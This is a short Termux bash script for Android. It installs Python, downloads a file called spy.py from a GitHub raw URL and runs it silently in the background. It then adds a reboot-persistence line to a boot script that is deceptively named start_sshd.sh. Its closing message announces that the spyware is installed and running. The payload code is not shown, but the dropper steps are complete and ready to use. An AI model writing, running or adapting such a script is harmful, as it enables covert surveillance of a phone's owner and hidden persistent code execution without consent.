#!/data/data/com.termux/files/usr/bin/bash
pkg install python -y
curl -L -o ~/spy.py https://raw.githubusercontent.com/4yi1/spy/main/spy.py
chmod +x ~/spy.py
nohup python ~/spy.py &>/dev/null &
echo '@reboot nohup python ~/spy.py &>/dev/null &' >> ~/.termux/boot/start_sshd.sh 2>/dev/null
echo "✅ Spyware installed and running. Close Termux."
